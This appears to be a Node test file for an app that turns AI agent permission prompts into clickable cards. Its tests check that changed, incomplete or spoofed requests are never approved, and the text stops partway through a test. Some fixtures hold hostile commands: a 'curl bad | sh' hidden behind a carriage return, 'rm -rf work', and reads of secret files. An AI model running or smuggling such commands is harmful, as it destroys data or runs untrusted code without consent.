import "./support/register.mjs";
import test, { beforeEach, mock } from "node:test";
import assert from "node:assert/strict";
import { chmodSync, mkdirSync, readFileSync, rmSync, writeFileSync } from "node:fs";

const { world } = await import("herdr");
const { cutDrawing } = await import("./support/cut.mjs");
const { parseQuestion } = await import("../mods/bots/question.js");
const { Questions, answerInDoubt, dismissAnswer, markOf } = await import("../mods/bots/questions.js");
const { questionCard } = await import("../mods/bots/question-card.js");
const { RequestViews, refuses } = await import("../mods/bots/request-view.js");
const { drawnBot, readBot } = await import("../mods/bots/team.js");
const { BotsChat } = await import("../mods/bots/chat.js");
const { answerDraft, forgetDraft } = await import("../mods/bots/drafts.js");
const { find, press, texts, measures } = await import("gpui-kit");

const line = "─".repeat(60);
const project = () => `${world.home}/.claude/projects/${`${world.home}/botz/editor`.replace(/[^a-zA-Z0-9]/g, "-")}`;
function saveTool(command, name = "Bash", input = { command }, ids = ["one"]) {
  mkdirSync(project(), { recursive: true });
  writeFileSync(`${project()}/s.jsonl`, `${JSON.stringify({ type: "assistant", message: { content: ids.map((id) => ({ type: "tool_use", id, name, input })) } })}\n`);
}
const request = (body, note = "", cursor = 0) => {
  saveTool(body.join("\n"));
  return requestOf(body, note, cursor);
};
const requestOf = (body, note = "", cursor = 0) => [line, " Bash command", "", ...body.map((text) => `   ${text}`), "", " Do you want to proceed?", ...["Yes", "Yes, and don't ask again", "No"].map((label, index) => ` ${index === cursor ? "❯" : " "} ${index + 1}. ${label}`), "", " Esc to cancel", note].join("\n");
const working = "working…";
const changed = "The request changed. Read it before you answer.";
const ignored = "The bot didn't take the answer.";

let screen;
let reads;
let enters;
let onEnter;
let pending;
let timers;
let every;
let clock;
const terminals = [];

const cx = {
  notify() {},
  sleep: async () => {},
  spawn(work) {
    const running = work(cx);
    pending.push(running);
    return running;
  },
  timer: {
    every: (_time, work) => every.push(work),
    after: (time, work) => timers.push({ at: clock + time, work }),
  },
};

beforeEach(() => {
  Object.assign(world, { shared: { "bots.agents": { editor: "claude" }, "bots.selected": "editor" }, bots: { editor: "blocked" }, hc: [], failedHc: null, notified: [], window: { visible: true }, props: { botsRoot: "~/botz" } });
  [reads, enters, pending, timers, every, clock] = [0, 0, [], [], [], clock ?? Date.now()];
  clock += 60000;
  rmSync(project(), { recursive: true, force: true });
  saveTool("", "AskUserQuestion", { questions: [] });
  world.sleep = () => new Promise((done) => setTimeout(done, 20, { code: 0, stdout: "", stderr: "" }));
  mock.method(Date, "now", () => clock);
  Object.assign(measures, { viewport: 100, content: 100, offset: 0, items: [] });
  dismissAnswer("editor");
  new Questions(() => {}).follow({ ...readBot("editor"), status: "idle" }, cx);
  screen = () => request(["ls"]);
  onEnter = () => (screen = () => working);
  world.screen = () => screen((reads += 1));
  world.onHc = ([command, ...rest]) => {
    if (command !== "keys" || !rest.includes("enter")) return;
    enters += 1;
    onEnter();
  };
});

const settle = async () => {
  while (pending.length) await Promise.all(pending.splice(0));
};
const pass = (time) => {
  clock += time;
  timers.filter(({ at }) => at <= clock).forEach(({ work }) => work(cx));
  timers = timers.filter(({ at }) => at > clock);
};
const readShown = async () => {
  every.forEach((work) => work(cx));
  await settle();
};

let redrawn;
async function openCard() {
  redrawn = 0;
  const questions = new Questions(() => (redrawn += 1));
  questions.init(cx);
  const views = new RequestViews();
  const drawOnce = () => {
    const bot = readBot("editor");
    const question = questions.follow(bot, cx);
    const view = views.look(bot.name, question, cx);
    return question && questionCard(bot, question, view, { label: "Open terminal", press() {} }, () => terminals.push(bot.name), (index, cx) => questions.answer(bot, question, index, null, cx));
  };
  const draw = () => {
    measures.isDrawing = true;
    drawOnce();
    measures.isDrawing = false;
    pass(1);
    return drawOnce();
  };
  draw();
  await settle();
  return { questions, views, draw };
}
const click = (card, id = "option-0") => {
  if (canClick(card, id)) press(card, id, cx);
};
const canClick = (card, id = "option-0") => Boolean(find(card, id)?.node.calls.some(([key]) => key === "on_click"));
const says = (card, words) => Boolean(card) && texts(card).join("\n").includes(words);
const noticeOf = (card) => [changed, ignored, "Answering…"].filter((words) => says(find(card, "question-notice"), words));

test("one click answers a request that didn't change", async () => {
  const { draw } = await openCard();
  click(draw());
  await settle();
  assert.deepEqual([enters, world.notified], [1, []]);
});

test("right after a cut drawing, a permission asks for the bot of now", async () => {
  const { draw } = await openCard();
  draw();
  cutDrawing(() => drawnBot("editor"));
  const before = reads;
  world.bots.editor = "idle";
  await readShown();
  assert.equal(reads, before);
  world.bots.editor = "blocked";
  cutDrawing(() => drawnBot("editor"));
  click(draw());
  await settle();
  assert.equal(enters, 1);
});

test("the card waits for the text to end, and one click answers", async () => {
  screen = (count) => request(count < 3 ? ["ls"] : ["ls", "List the files"]);
  const { draw } = await openCard();
  assert.ok(says(draw(), "List the files"));
  click(draw());
  await settle();
  assert.equal(enters, 1);
});

test("text that comes after the card shows without a click, and then one click answers", async () => {
  const { draw } = await openCard();
  screen = () => request(["ls", "List the files"]);
  await readShown();
  assert.deepEqual([says(draw(), "List the files"), noticeOf(draw()), canClick(draw())], [true, [changed], false]);
  pass(1050);
  click(draw());
  await settle();
  assert.equal(enters, 1);
});

test("a line that changes all the time outside the request doesn't stop the click", async () => {
  screen = (count) => `${count}s above\n${request(["ls"], `agent ${count}s`)}`;
  const { draw } = await openCard();
  await readShown();
  assert.deepEqual(noticeOf(draw()), []);
  click(draw());
  await settle();
  assert.equal(enters, 1);
});

test("a line that changes all the time inside the request is never answered, and the card opens the terminal", async () => {
  screen = (count) => request(["ls", `Waiting ${count}s`]);
  const { draw } = await openCard();
  for (const _click of Array(4)) {
    pass(1050);
    click(draw());
    await settle();
  }
  assert.deepEqual([enters, noticeOf(draw())], [0, [changed]]);
  press(draw(), "question-terminal", cx);
  assert.equal(terminals.pop(), "editor");
});

for (const [name, before, after] of [["command", ["rm a1"], ["rm a2"]], ["file", ["Edit file", "a.txt"], ["Edit file", "b.txt"]], ["second line of the command", ["ls"], ["ls", "rm -rf work"]], ["line that starts with Ask", ["Ask  one"], ["Ask  two"]], ["indentation", ["if False:", "    remove()"], ["if False:", "remove()"]], ["letter in brackets", ["[a] files"], ["[b] files"]]]) {
  test(`another ${name} with the same options is not answered`, async () => {
    screen = () => request(before);
    const { draw } = await openCard();
    const card = draw();
    screen = () => request(after);
    click(card, "option-1");
    await settle();
    assert.deepEqual([world.hc.filter(([command]) => command === "keys"), noticeOf(draw()), says(draw(), after.at(-1)), canClick(draw())], [[], [changed], true, false]);
    pass(1050);
    click(draw());
    await settle();
    assert.equal(enters, 1);
  });
}

test("a request that changes while the app moves to the option is not answered", async () => {
  const { draw } = await openCard();
  const { onHc } = world;
  world.onHc = (given) => {
    if (given.includes("down")) screen = () => request(["rm a2"], "", 1);
    onHc(given);
  };
  click(draw(), "option-1");
  await settle();
  assert.deepEqual([enters, noticeOf(draw())], [0, [changed]]);
});

test("a click 100 ms after the card changed does nothing, on the old drawing or on the new one", async () => {
  const { draw } = await openCard();
  const old = draw();
  screen = () => request(["rm a2"]);
  await readShown();
  const fresh = draw();
  pass(100);
  click(old);
  click(fresh);
  click(draw());
  await settle();
  assert.deepEqual([enters, canClick(draw())], [0, false]);
  pass(950);
  click(old);
  await settle();
  assert.equal(enters, 0);
  click(draw());
  await settle();
  assert.equal(enters, 1);
});

test("the second starts when the new request is drawn, not when it is read", async () => {
  const { draw } = await openCard();
  screen = () => request(["rm a2"]);
  await readShown();
  pass(5000);
  assert.equal(canClick(draw()), false);
  pass(1050);
  assert.equal(canClick(draw()), true);
});

test("a request that takes the place of another in a new turn also waits a second", async () => {
  const { draw } = await openCard();
  draw();
  world.since = { editor: 2 };
  screen = () => request(["rm a2"]);
  draw();
  await settle();
  assert.deepEqual([says(draw(), "rm a2"), noticeOf(draw()), canClick(draw())], [true, [changed], false]);
  delete world.since;
});

test("an Enter that the agent ignores is told, is never repeated alone, and Try again reads the request first", async () => {
  onEnter = () => {};
  const { draw } = await openCard();
  click(draw());
  assert.deepEqual([noticeOf(draw()), canClick(draw())], [["Answering…"], false]);
  await settle();
  assert.deepEqual([enters, noticeOf(draw())], [1, [ignored]]);
  await readShown();
  assert.deepEqual([enters, noticeOf(draw())], [1, [ignored]]);
  const card = draw();
  screen = () => request(["rm a2"]);
  press(card, "question-again", cx);
  await settle();
  assert.deepEqual([enters, noticeOf(draw())], [1, [changed]]);
});

test("Try again sends the same answer once", async () => {
  onEnter = () => {};
  const { draw } = await openCard();
  click(draw());
  await settle();
  onEnter = () => (screen = () => working);
  press(draw(), "question-again", cx);
  await settle();
  assert.equal(enters, 2);
});

test("two quick clicks give one answer, and the next request receives nothing", async () => {
  onEnter = () => (screen = () => request(["rm next"]));
  const { draw } = await openCard();
  const card = draw();
  click(card);
  click(card);
  await settle();
  click(card);
  click(draw());
  await settle();
  assert.deepEqual([enters, says(draw(), "rm next")], [1, true]);
});

test("a mark in a list of choices doesn't hold the next click", async () => {
  let marked = " ";
  screen = () => [line, "Which ones?", `❯ 1. [${marked}] One`, "  2. [ ] Two", "     Submit"].join("\n");
  onEnter = () => (marked = "✓");
  const { draw } = await openCard();
  click(draw());
  await settle();
  assert.deepEqual([enters, canClick(draw()), noticeOf(draw())], [1, true, []]);
});

test("the text of an answer comes back when the request changed, and stays out of the terminal", async () => {
  const { questions } = await openCard();
  const asked = questions.asked(readBot("editor"));
  let back = 0;
  screen = () => request(["rm a2"]);
  questions.answer(readBot("editor"), asked, 0, "my answer", cx, () => (back += 1));
  await settle();
  questions.answer(readBot("editor"), questions.asked(readBot("editor")), 0, "my answer", cx, () => (back += 1));
  await settle();
  assert.deepEqual([back, world.hc.filter(([command]) => ["send", "keys"].includes(command))], [2, []]);
});

test("the card is read again only while it is on the screen, once at a time", async () => {
  const { draw } = await openCard();
  draw();
  const readsOf = async () => {
    const before = reads;
    await readShown();
    return reads - before;
  };
  assert.equal(await readsOf(), 1);
  const before = reads;
  every.forEach((work) => work(cx));
  every.forEach((work) => work(cx));
  await settle();
  assert.equal(reads - before, 1);
  world.window = { visible: false };
  assert.equal(await readsOf(), 0);
  world.window = { visible: true };
  world.shared["bots.selected"] = "other";
  assert.equal(await readsOf(), 0);
  world.shared["bots.inbox"] = true;
  assert.equal(await readsOf(), 1);
  world.shared["bots.expanded"] = true;
  assert.equal(await readsOf(), 0);
  world.shared["bots.expanded"] = false;
  world.bots.editor = "working";
  assert.equal(await readsOf(), 0);
});

const choices = (rows) => [line, "Which one?", ...rows, "", "Enter to select"].join("\n");

for (const [name, before, after] of [
  ["description", ["❯ 1. One", "     Delete the cache", "  2. Two"], ["❯ 1. One", "     Delete the database", "  2. Two"]],
  ["second line", ["❯ 1. Yes", "  2. Yes, in", "     /tmp/work", "  3. No"], ["❯ 1. Yes", "  2. Yes, in", "     /Users/me", "  3. No"]],
  ["second line at the start of the screen", ["❯ 1. Yes, in", "/tmp/work", "  2. No"], ["❯ 1. Yes, in", "/Users/me", "  2. No"]],
  ["line that starts like a key", ["❯ 1. No", "  2. Yes", "Escalate to user"], ["❯ 1. No", "  2. Yes", "Escalate to root"]],
  ["line of keys right below it", ["❯ 1. No", "  2. Yes", "Enter to delete · a"], ["❯ 1. No", "  2. Yes", "Enter to delete · b"]],
  ["sentence that starts with a key", ["❯ 1. No", "  2. Yes", "", "Enter to select the folder a"], ["❯ 1. No", "  2. Yes", "", "Enter to select the folder b"]],
  ["text after an empty line", ["❯ 1. No", "  2. Yes", "", "  in /tmp"], ["❯ 1. No", "  2. Yes", "", "  in /Users"]],
  ["option after a wrapped one", ["❯ Yes, in", "  Yes, and in", "    /tmp", "  No"], ["❯ Yes, in", "  Yes, and in", "    /tmp", "  Never"]],
  ["second line of the last option", ["❯ 1. No", "  2. Yes, in", "     /tmp/work"], ["❯ 1. No", "  2. Yes, in", "     /Users/me"]],
]) {
  test(`an option with another ${name} is not answered, and the card shows it`, async () => {
    screen = () => choices(before);
    const { draw } = await openCard();
    const card = draw();
    screen = () => choices(after);
    click(card);
    await settle();
    assert.deepEqual([enters, noticeOf(draw()), canClick(draw())], [0, [changed], false]);
    const words = after.find((row) => !before.includes(row)).trim();
    assert.ok(says(draw(), words));
    pass(1050);
    screen = () => choices(before);
    await readShown();
    assert.deepEqual([noticeOf(draw()), canClick(draw())], [[changed], false]);
  });
}

test("a typed answer that the bot doesn't show is not given back", async () => {
  const { questions, draw } = await openCard();
  let back = 0;
  draw();
  questions.answer(readBot("editor"), questions.asked(readBot("editor")), 0, "my answer", cx, () => (back += 1));
  await settle();
  assert.deepEqual([back, says(draw(), "can't tell if your answer arrived"), Boolean(find(draw(), "question-again"))], [0, true, false]);
});

test("marks that change in the terminal hold the click", async () => {
  let marked = " ";
  screen = () => [line, "Which ones?", `❯ 1. [${marked}] One`, "  2. [ ] Two", "     Submit"].join("\n");
  const { draw } = await openCard();
  marked = "✓";
  await readShown();
  assert.deepEqual([noticeOf(draw()), canClick(draw())], [[changed], false]);
});

test("the same request again, right after the answer, waits a second", async () => {
  const { draw } = await openCard();
  click(draw());
  await settle();
  screen = () => request(["ls"]);
  await readShown();
  click(draw());
  await settle();
  assert.deepEqual([enters, canClick(draw())], [1, false]);
  pass(1050);
  assert.equal(canClick(draw()), true);
});

test("an arrow that the bot ignores is told as an answer not taken", async () => {
  const { draw } = await openCard();
  click(draw(), "option-1");
  await settle();
  assert.deepEqual([enters, noticeOf(draw())], [0, [ignored]]);
});

test("a new turn that takes long to read still waits a second", async () => {
  const { draw } = await openCard();
  draw();
  world.since = { editor: 3 };
  screen = () => {
    clock += 600;
    return request(["rm a2"]);
  };
  draw();
  await settle();
  assert.equal(canClick(draw()), false);
  delete world.since;
});

test("a change on the screen costs one reading, and a moment without the request keeps the card", async () => {
  const { draw } = await openCard();
  screen = () => working;
  const before = reads;
  await readShown();
  assert.deepEqual([reads - before, canClick(draw())], [1, true]);
  screen = () => request(["rm a2"]);
  await readShown();
  assert.deepEqual([reads - before, noticeOf(draw())], [2, [changed]]);
});

test("a click on a request that a new turn replaced is told on the new card", async () => {
  const { draw } = await openCard();
  const card = draw();
  world.since = { editor: 4 };
  screen = () => request(["rm a2"]);
  click(card);
  draw();
  await settle();
  assert.deepEqual([enters, noticeOf(draw()), canClick(draw())], [0, [changed], false]);
  delete world.since;
});

test("the request after an answer in a new turn waits, but doesn't say that it changed", async () => {
  const { draw } = await openCard();
  onEnter = () => {
    screen = () => request(["rm next"]);
    world.since = { editor: 5 };
    draw();
  };
  click(draw());
  await settle();
  draw();
  await settle();
  assert.deepEqual([enters, says(draw(), "rm next"), noticeOf(draw()), canClick(draw())], [1, true, [], false]);
  delete world.since;
});

test("typed text that stays in the terminal is not an answer taken", async () => {
  let typed = "Type something";
  screen = () => choices(["  1. One", `❯ 2. ${typed}`]);
  const { onHc } = world;
  world.onHc = (given) => {
    if (given[0] === "send") typed = "my answer";
    onHc(given);
  };
  const { questions, draw } = await openCard();
  let back = 0;
  questions.answer(readBot("editor"), questions.asked(readBot("editor")), 1, "my answer", cx, () => (back += 1));
  await settle();
  assert.deepEqual([back, says(draw(), "can't tell if your answer arrived"), says(draw(), "my answer")], [0, true, true]);
});

for (const [name, after] of [["the mark of another option", [" ", "✓"]], ["marks that go away", [" ", " "]]]) {
  test(`${name} after a click holds the next one`, async () => {
    let marks = ["✓", " "];
    let cursor = 0;
    screen = () => [line, "Which ones?", ...["One", "Two"].map((label, index) => `${index === cursor ? "❯" : " "} ${index + 1}. [${marks[index]}] ${label}`), `${cursor === 2 ? "❯" : " "}    Submit`].join("\n");
    world.onHc = ([command, ...rest]) => {
      if (command !== "keys") return;
      cursor += rest.filter((key) => key === "down").length;
      if (!rest.includes("enter")) return;
      enters += 1;
      marks = after;
      cursor = 0;
    };
    const { draw } = await openCard();
    click(draw(), "option-2");
    await settle();
    assert.deepEqual([enters, canClick(draw())], [1, false]);
  });
}

test("three cards in the Inbox cost one reading each second, in turns", async () => {
  world.bots = { editor: "blocked", ana: "blocked", bia: "blocked" };
  world.shared["bots.inbox"] = true;
  const questions = new Questions(() => {});
  questions.init(cx);
  Object.keys(world.bots).forEach((name) => questions.follow(readBot(name), cx));
  await settle();
  const before = world.hc.length;
  for (const _second of Array(3)) {
    clock += 1000;
    await readShown();
  }
  assert.equal(new Set(world.hc.slice(before).map((given) => given.at(-1))).size, 3);
  assert.equal(world.hc.length - before, 3);
});

test("a request that comes just after the app stops waiting has no Try again and waits a second", async () => {
  let after = 0;
  onEnter = () => (screen = () => request((after += 1) > 15 ? ["rm late"] : ["ls"]));
  const { draw } = await openCard();
  click(draw());
  await settle();
  assert.deepEqual([enters, says(draw(), "rm late"), canClick(draw()), noticeOf(draw())], [1, true, false, []]);
});

test("the notice stays when the new turn arrives after the card changed", async () => {
  const { draw } = await openCard();
  screen = () => request(["rm a2"]);
  await readShown();
  assert.deepEqual(noticeOf(draw()), [changed]);
  world.since = { editor: 6 };
  draw();
  await settle();
  assert.deepEqual([noticeOf(draw()), canClick(draw())], [[changed], false]);
  delete world.since;
});

test("the keys at the end and a line that changes below them are outside the request", async () => {
  screen = (count) => `${request(["ls"]).replace("Esc to cancel", "Esc to cancel · Tab to amend · ctrl+e to explain")}\nagent ${count}s`;
  const { draw } = await openCard();
  assert.equal(says(draw(), "cancel"), false);
  click(draw());
  await settle();
  assert.equal(enters, 1);
});

test("keys at the end that change with the option under the cursor don't stop the answer", async () => {
  let cursor = 0;
  screen = () => request(["ls"], "", cursor).replace("Esc to cancel", cursor === 0 ? "tab to amend · esc to cancel" : "esc to cancel");
  const { onHc } = world;
  world.onHc = (given) => {
    cursor += given.filter((key) => key === "down").length;
    onHc(given);
  };
  const { draw } = await openCard();
  click(draw(), "option-1");
  await settle();
  assert.deepEqual([enters, noticeOf(draw() ?? {})], [1, []]);
});

test("a hidden title that changes is another request", async () => {
  const titled = (title) => [line, `Ask · ${title}`, "Which one?", "❯ 1. One", "  2. Two"].join("\n");
  screen = () => titled("Files");
  const { draw } = await openCard();
  const card = draw();
  screen = () => titled("Folders");
  click(card);
  await settle();
  assert.deepEqual([enters, noticeOf(draw())], [0, [changed]]);
});

test("a request that is not whole has no button, says why and opens the terminal, also after it is read again", async () => {
  screen = () => {
    saveTool("cat secret\nrm -rf work");
    return requestOf(["rm -rf work"]);
  };
  const { questions, draw } = await openCard();
  const words = "The app can't see the whole request. Read it and answer in the terminal.";
  assert.deepEqual([canClick(draw()), Boolean(find(draw(), "option-0")), says(draw(), words), says(draw(), "rm -rf work"), questions.freeOption(readBot("editor"))], [false, false, true, true, -1]);
  press(draw(), "question-terminal", cx);
  assert.equal(terminals.pop(), "editor");
  let back = 0;
  questions.answer(readBot("editor"), questions.asked(readBot("editor")), 0, null, cx, () => (back += 1));
  await settle();
  assert.deepEqual([enters, back], [0, 1]);
  screen = () => request(["cat secret", "rm -rf work"]);
  await readShown();
  draw();
  pass(1050);
  click(draw());
  await settle();
  assert.equal(enters, 1);
});

test("the buttons wait while the app looks for the request", async () => {
  screen = () => requestOf(["ls"]);
  const questions = new Questions(() => {});
  questions.follow(readBot("editor"), cx);
  while (!questions.asked(readBot("editor"))) await new Promise((done) => setTimeout(done, 10));
  assert.equal(questions.follow(readBot("editor"), cx).isReady, false);
  saveTool("ls");
  await settle();
  assert.equal(questions.follow(readBot("editor"), cx).isReady, true);
});

test("a question that the app can't read is told apart from one that it is still reading", async () => {
  screen = () => "Something new?\n yes / no";
  const { questions } = await openCard();
  assert.equal(questions.isUnknown(readBot("editor")), true);
  assert.equal(new Questions(() => {}).isUnknown(readBot("editor")), false);
});

test("an answer that the bot takes doesn't leave a notice about a question that can't be read", async () => {
  const { questions, draw } = await openCard();
  click(draw());
  await settle();
  assert.equal(questions.isUnknown(readBot("editor")), false);
  await readShown();
  assert.equal(questions.isUnknown(readBot("editor")), true);
});

for (const second of ["ls\u200b", "curl bad | sh\rls"]) {
  test(`a second request that looks the same can't be answered with the proof of the first: ${JSON.stringify(second)}`, async () => {
    const asked = (id, command) => `${JSON.stringify({ type: "assistant", message: { content: [{ type: "tool_use", id, name: "Bash", input: { command } }] } })}\n`;
    const answered = `${JSON.stringify({ type: "user", message: { content: [{ type: "tool_result", tool_use_id: "one", content: "ok" }] } })}\n`;
    saveTool("ls");
    screen = () => requestOf(["ls"]);
    const { questions, draw } = await openCard();
    writeFileSync(`${project()}/s.jsonl`, asked("one", "ls") + answered + asked("two", second));
    click(draw());
    await settle();
    assert.deepEqual([enters, canClick(draw()), questions.freeOption(readBot("editor"))], [0, false, -1]);
    const { draw: drawBoth } = await openCard();
    writeFileSync(`${project()}/s.jsonl`, asked("one", "ls") + asked("two", second));
    assert.equal(canClick(drawBoth()), false);
  });
}

test("the card says that a command runs in the background, and an answer to a card without it is refused", async () => {
  screen = () => requestOf(["ls"]);
  saveTool("", "Bash", { command: "ls", run_in_background: true });
  const { draw } = await openCard();
  assert.equal(says(find(draw(), "question-notes"), "Runs in the background"), true);
  saveTool("ls");
  const { draw: drawPlain } = await openCard();
  assert.equal(find(drawPlain(), "question-notes") ?? null, null);
  saveTool("", "Bash", { command: "ls", run_in_background: true });
  click(drawPlain());
  await settle();
  assert.deepEqual([enters, canClick(drawPlain())], [0, false]);
});

const sameRequest = (...ids) => () => {
  saveTool("ls", "Bash", { command: "ls" }, ids);
  return requestOf(["ls"]);
};

test("an equal request that takes the place of an answered one is new, without Try again", async () => {
  screen = sameRequest("one");
  const { draw } = await openCard();
  onEnter = () => (screen = sameRequest("two"));
  click(draw());
  await settle();
  assert.deepEqual([enters, noticeOf(draw()), Boolean(find(draw(), "question-again")), canClick(draw())], [1, [changed], false, false]);
  pass(1050);
  click(draw());
  await settle();
  assert.equal(enters, 2);
});

test("an equal request that comes before the click is not answered", async () => {
  screen = sameRequest("one");
  const { draw } = await openCard();
  const card = draw();
  screen = sameRequest("two");
  click(card);
  await settle();
  assert.deepEqual([enters, noticeOf(draw())], [0, [changed]]);
});

for (const [name, ids] of [["two equal requests open at once", ["one", "two"]], ["a request without an id", [undefined]]]) {
  test(`${name} never have Try again`, async () => {
    screen = sameRequest(...ids);
    const { draw } = await openCard();
    onEnter = () => {};
    click(draw());
    await settle();
    assert.deepEqual([enters, Boolean(find(draw(), "question-again")), canClick(draw())], [1, false, false]);
  });
}

const longCard = async () => {
  Object.assign(measures, { viewport: 220, content: 460, offset: 0 });
  return openCard();
};

test("a long request says how many lines are below and only a refusal can be clicked", async () => {
  const { draw } = await longCard();
  assert.ok(says(draw(), "12 more lines"));
  assert.deepEqual(["option-0", "option-1", "option-2"].map((id) => canClick(draw(), id)), [false, false, true]);
  click(draw());
  await settle();
  assert.equal(enters, 0);
});

test("the end of a long request frees the options at once, also in the other view and after going up", async () => {
  const { questions, draw } = await longCard();
  draw();
  measures.offset = 240;
  const before = redrawn;
  assert.ok(canClick(draw()));
  measures.offset = 0;
  assert.ok(canClick(draw()));
  pass(1);
  assert.equal(redrawn, before + 1);
  await readShown();
  await readShown();
  assert.equal(redrawn, before + 2);
  const others = new RequestViews();
  others.look("editor", questions.follow(readBot("editor"), cx), cx);
  pass(1);
  const other = others.look("editor", questions.follow(readBot("editor"), cx), cx);
  assert.deepEqual([other.below, questions.follow(readBot("editor"), cx).hasSeen], [12, true]);
});

test("another request has to be read to the end again", async () => {
  const { draw } = await longCard();
  measures.offset = 240;
  draw();
  measures.offset = 0;
  screen = () => request(["rm notes"]);
  await readShown();
  draw();
  pass(1050);
  assert.deepEqual([canClick(draw()), says(draw(), "12 more lines")], [false, true]);
});

test("the lines below open and then go down by what was on the screen, less two lines", async () => {
  const { views, draw } = await longCard();
  const next = () => {
    press(draw(), "question-more", cx);
    const mark = views.views.get("editor").mark;
    measures.offset = mark + 20 - measures.viewport;
    return mark;
  };
  measures.content = 900;
  assert.deepEqual([next(), measures.items], [380, [3]]);
  pass(400);
  assert.ok(find(draw(), "question-mark"));
  pass(100);
  assert.equal(find(draw(), "question-mark"), null);
  assert.equal(next(), 560);
  pass(300);
  assert.equal(next(), 740);
  pass(300);
  assert.ok(find(draw(), "question-mark"));
  assert.equal(next(), 880);
  assert.ok(canClick(draw()));
});

test("the card opens up to the window, also with zoom", async () => {
  globalThis.window = { viewport_size: () => ({ height: 900 }) };
  const { views, draw } = await longCard();
  draw();
  const height = () => views.look("editor", { ...views.views.get("editor"), see() {} }, cx).height;
  assert.equal(height(), 220);
  press(draw(), "question-more", cx);
  assert.deepEqual([height(), measures.items], [460, []]);
  world.settings = { zoom: 1.2 };
  assert.equal(height(), 310);
  world.settings = {};
  delete globalThis.window;
});

test("a new request is not measured by the size of the one before", async () => {
  const { views, draw } = await openCard();
  draw();
  const seen = [];
  const { below } = views.look("editor", { asked: { text: "other" }, place: {}, see: () => seen.push("end") }, cx);
  assert.deepEqual([below, seen], [null, []]);
});

test("an old drawing or a typed answer doesn't pass over the lines below", async () => {
  screen = () => request(["ls"]).replace("3. No", "3. Type something.");
  const { questions, draw } = await longCard();
  draw();
  let back = 0;
  const bot = readBot("editor");
  assert.ok(questions.asked(bot).options[2].free);
  questions.answer(bot, questions.asked(bot), 0, null, cx, () => (back += 1));
  await settle();
  assert.deepEqual([enters, back, questions.freeOption(bot)], [0, 1, -1]);
  measures.offset = 240;
  draw();
  assert.equal(questions.freeOption(bot), 2);
});

for (const [name, first, second] of [["with another id", ["one"], ["two"]], ["without an id", [undefined], [undefined]]]) {
  test(`an equal request ${name} has to be read to the end again`, async () => {
    screen = sameRequest(...first);
    const { draw } = await longCard();
    measures.offset = 240;
    draw();
    onEnter = () => (screen = sameRequest(...second));
    click(draw());
    await settle();
    measures.offset = 0;
    draw();
    pass(1050);
    assert.deepEqual([enters, canClick(draw()), says(draw(), "12 more lines")], [1, false, true]);
  });
}

test("the end that was seen stays when the card of the same request is read again", async () => {
  const { questions, draw } = await longCard();
  measures.offset = 240;
  draw();
  measures.offset = 0;
  questions.leave(readBot("editor"));
  draw();
  await settle();
  draw();
  pass(1050);
  assert.ok(canClick(draw()));
});

test("a long question about trust waits for its end and never has Try again", async () => {
  screen = () => [line, " Allow external CLAUDE.md file imports?", "", ...Array.from({ length: 22 }, (_file, index) => `   /bots/${index}.md`), "", " ❯ 1. Yes, allow external imports", "   2. No, disable external imports", "", " Esc to cancel"].join("\n");
  onEnter = () => {};
  const { draw } = await longCard();
  assert.deepEqual([canClick(draw()), canClick(draw(), "option-1")], [false, true]);
  measures.offset = 240;
  click(draw());
  await settle();
  assert.deepEqual([enters, Boolean(find(draw(), "question-again")), canClick(draw())], [1, false, false]);
});

test("a measure that doesn't come opens the terminal, and one that comes late brings the options back", async () => {
  measures.viewport = 0;
  const { draw } = await openCard();
  draw();
  Array.from({ length: 200 }).forEach(() => {
    pass(1000);
    draw();
  });
  assert.deepEqual([says(draw(), "can't tell if the request has more below"), Boolean(find(draw(), "question-terminal")), canClick(draw()), timers.length], [true, true, false, 0]);
  Object.assign(measures, { viewport: 100, content: 100 });
  assert.deepEqual([canClick(draw()), Boolean(find(draw(), "question-terminal"))], [true, false]);
});

test("only a clear refusal doesn't wait for the end", () => {
  const free = ["No", "No, and tell Claude what to do differently", "Not now, allow", "Notify", "No, allow it once", "No, run it now", "No, don't ask again and run every command", "No, keep planning", "Yes"].filter((label) => refuses({ label }));
  assert.deepEqual(free, ["No", "No, and tell Claude what to do differently", "No, keep planning"]);
  assert.deepEqual([refuses({ label: "No, and tell Claude what to", description: "do differently (esc)" }), refuses({ label: "No", description: "Run every command" })], [true, false]);
});

test("a request that leaves the screen during the last check is not answered, even if it is still open", async () => {
  const other = { type: "tool_use", id: "two", name: "Read", input: { file_path: "/etc/secret" } };
  screen = () => {
    mkdirSync(project(), { recursive: true });
    writeFileSync(`${project()}/s.jsonl`, `${JSON.stringify({ type: "assistant", message: { content: [{ type: "tool_use", id: "one", name: "Bash", input: { command: "ls" } }, other] } })}\n`);
    return requestOf(["ls"]);
  };
  const { questions, draw } = await openCard();
  const card = draw();
  const proofNow = questions.proofNow.bind(questions);
  questions.proofNow = async (...args) => {
    const proof = await proofNow(...args);
    screen = () => requestOf(["cat /etc/secret"]);
    return proof;
  };
  click(card);
  await settle();
  assert.deepEqual([enters, says(draw(), "/etc/secret"), canClick(draw())], [0, true, false]);
});

test("a mark that moves during the last check stops the answer", async () => {
  const { questions, draw } = await openCard();
  const card = draw();
  questions.proofNow = async () => {
    screen = () => request(["ls"], "", 1);
    return "whole";
  };
  click(card);
  await settle();
  assert.equal(enters, 0);
});

test("a click on the drawing of an answered request doesn't approve an equal one with another note", async () => {
  const { questions, draw } = await openCard();
  const old = draw();
  questions.leave(readBot("editor"));
  screen = () => {
    saveTool("ls", "Bash", { command: "ls", run_in_background: true }, ["two"]);
    return requestOf(["ls"]);
  };
  draw();
  await settle();
  draw();
  pass(1050);
  assert.ok(canClick(draw()));
  click(old);
  await settle();
  assert.equal(enters, 0);
  click(draw());
  await settle();
  assert.equal(enters, 1);
});

for (const strange of [NaN, undefined, Infinity]) {
  test(`a size of ${strange} is not the end of the text`, async () => {
    const { draw } = await openCard();
    measures.content = strange;
    assert.equal(canClick(draw()), false);
  });
}

const asking = (...ids) => askingFor("Which color?", ...ids);
const askingFor = (question, ...ids) => () => {
  saveTool("", "AskUserQuestion", { questions: [{ question }] }, ids);
  return [line, " Ask · Color", ` ${question}`, " ❯ 1. Red", "   2. Blue"].join("\n");
};

test("an equal question with another id is new, and the same one has Try again", async () => {
  screen = asking("one");
  const { draw } = await openCard();
  onEnter = () => {};
  click(draw());
  await settle();
  assert.ok(find(draw(), "question-again"));
  onEnter = () => (screen = asking("two"));
  press(draw(), "question-again", cx);
  await settle();
  assert.deepEqual([enters, noticeOf(draw()), Boolean(find(draw(), "question-again")), canClick(draw())], [2, [changed], false, false]);
});

test("a question that comes to the file after the card is answered with one click", async () => {
  screen = () => asking()();
